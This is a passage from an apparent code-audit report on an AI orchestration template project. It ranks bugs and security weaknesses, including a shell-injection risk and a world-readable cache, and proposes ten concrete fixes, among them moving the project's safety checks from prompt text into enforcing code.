The doc lists KIMCHI.md itself in the "NEVER commit" list but no enforcement exists. The `antigravity-init.sh` `IGNORE_ENTRIES` does include `KIMCHI.md` — actually it does, on line 55. ✓ So this is correct. **D5 is a false alarm.**

### D6. `success_criteria.md` SC-10 says "no `head -c 50000` in build_and_test.sh" but the SC is pending
**File:** `success_criteria.md:30`

SC-10 is documented as "PENDING" but the diff (`IMPL_CHANGES.diff`) shows the prior audit *thought* it was fixed. Status drift between docs and code.

### D7. `test_kimchi.log` shows the `cmd()` export-failure on every dry-run
**File:** `test_kimchi.log:1-2`

The first two lines of the test log are bash errors. The dry-run banner prints after, suggesting these errors are non-fatal but they pollute every run.

---

## Security vs. correctness summary

The single most dangerous class of issues:

1. **State-machine that re-runs the full plan on `BUGFIX PLANNED`** (C1) — every other reliability bug compounds here.
2. **`script -qc` shell injection** (C3) — prompt file content is bash-evaluated; this is a CVE-class issue if this template is ever used on untrusted diffs.
3. **`cmd()` `export -f` with `[[ ... ]]`** (C6) — confirmed broken in `test_kimchi.log`.
4. **`mark-bugfix-complete` no-op** (C2) — can falsely mark a plan complete.
5. **`git rev-parse HEAD` on empty repo** (C4) — silently produces empty diffs.

The single most insidious class:

1. **Three different regexes for the same logical section** (L2) — round-trip broken between `check-active` / `check-no-bugs` / `extract-bugfix` / `inject-bugfix`. Test files in the success criteria use `/dev/null` and don't exercise the regexes on real-shaped input.
2. **Status regex matches any backticked string** (L4) — silent corruption of plans with code-block references to status names.
3. **Compression cache at predictable, world-readable path** (S1).

---

## Concrete fixes — top 10 by impact

| # | Fix | Files | Lines |
|---|-----|-------|-------|
| 1 | Add path guard: refuse to run `antigravity-init` in `$HOME`, `/`, or empty | `antigravity-init.sh` | 19-20 |
| 2 | Replace `git rev-parse HEAD` with `git rev-parse --verify HEAD` | `build_and_test.sh` | 417 |
| 3 | `inject-bugfix` should not re-run on `BUGFIX PLANNED` — use a "phase marker" field, or move the re-run gate to a new command `resume-bugfix` | `build_and_test.sh`, `orchestrator.py` | 921-924, 124-128 |
| 4 | `mark-bugfix-complete` should verify against `success_criteria.md` and test pass; require explicit `--force` to override | `orchestrator.py` | 264-272 |
| 5 | `script -qc "..."` → pipe prompt on stdin or use `printf %q` | `build_and_test.sh` | 686-690 |
| 6 | Make `cmd()` bash-3.2 / POSIX-compatible: replace `[[ ... ]]` with `[ ... ]` and don't `export -f` | `build_and_test.sh` | 61-78 |
| 7 | Use `grep -Fxq` for `.gitignore` checks; use `cp -P --no-clobber`; use `printf %q` for all shell-quoted paths | `antigravity-init.sh` | 105, 240, 81-84 |
| 8 | SQLiteCompressionBackend: open one connection in `__init__`, set WAL mode, mmap, etc.; `items()` is a single `SELECT *` | `orchestrator.py` | 33-160 |
| 9 | All four orchestrator commands (check-active, check-no-bugs, extract-bugfix, inject-bugfix) should use a *single* section-parser function with a documented regex | `orchestrator.py` | 124-238 |
| 10 | Compress with `haiku` (or the cheapest available model) by default, not `opus` | `orchestrator.py` | 280 |

---

## Final notes

This is a *template* project — a bootstrap kit for "AI orchestration." The bugs cluster around the boundary between *prompts given to a model* and *deterministic code*. The docs (`KIMCHI.md`, `success_criteria.md`, `implementation_plan.md`) describe a contract; the code approximates it with shell scripts and Python regexes that are correct on the happy path and silently wrong everywhere else.

The biggest single deviation from stated intent: **`KIMCHI.md` markets the system as a hard contract, but every "NEVER" / "MUST" / "MANDATORY" is enforced by a polite suggestion in natural language.** The shell script and orchestrator provide no programmatic enforcement of any safety property. If the executor model is swapped for a less safety-tuned variant, or if a user edits the markdown, every guarantee silently evaporates.

**The single highest-leverage fix is to introduce a small JSON sidecar or schema field in `implementation_plan.md` and have the orchestrator parse it with a real parser (not regex), while moving the safety checks (gitignore, no-commit, status transitions) from "remind the model" to "the shell script enforces it."**
